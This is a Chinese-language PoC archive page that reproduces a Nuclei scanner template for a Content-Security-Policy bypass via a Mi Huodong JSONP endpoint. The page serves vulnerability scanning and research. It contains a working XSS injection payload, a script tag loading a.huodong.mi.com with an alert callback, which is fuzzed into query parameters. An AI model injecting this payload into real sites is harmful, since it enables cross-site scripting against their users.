---
title: 'mi-huodong-csp-bypass: Content-Security-Policy Bypass - Mi Huodong'
cve: ''
severity: 中危
type: ''
vendor: ''
product: mi-huodong
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/mi-huodong-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/AJciJsnis7CO8rLUGzydO-9GfWQ8CdnsFr1vLAzSG_-PUrVw5zBzyC8xtx74blHmS-3oNwFCDyHt3UdiakV8cwCuarAzdhVaHatdJQVSSus-lIU
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-mi-huodong_26662
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
---

# mi-huodong-csp-bypass: Content-Security-Policy Bypass - Mi Huodong

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AJciJsnis7CO8rLUGzydO-9GfWQ8CdnsFr1vLAzSG_-PUrVw5zBzyC8xtx74blHmS-3oNwFCDyHt3UdiakV8cwCuarAzdhVaHatdJQVSSus-lIU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：mi-huodong
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: mi-huodong-csp-bypass

info:
  name: Content-Security-Policy Bypass - Mi Huodong
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,mi-huodong,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "mi.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: mi_huodong_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://a.huodong.mi.com/postfree/postfree?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "mi_huodong_csp_xss == true"
# digest: 4a0a004730450220708515c17978bc1fba89e442ab519c44e27488945f8bd3e0d35108cfe1d64f5a022100ae7eca4789b831357c03bf4d01cf0c5a3576574eacb7081e0b5bca6dfa8dcf5a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mi-huodong-csp-bypass-content-security-policy-bypass-mi-huodong.yaml`](../../pocs/2025/2025_mi-huodong-csp-bypass-content-security-policy-bypass-mi-huodong.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/mi-huodong-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-mi-huodong_26662
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
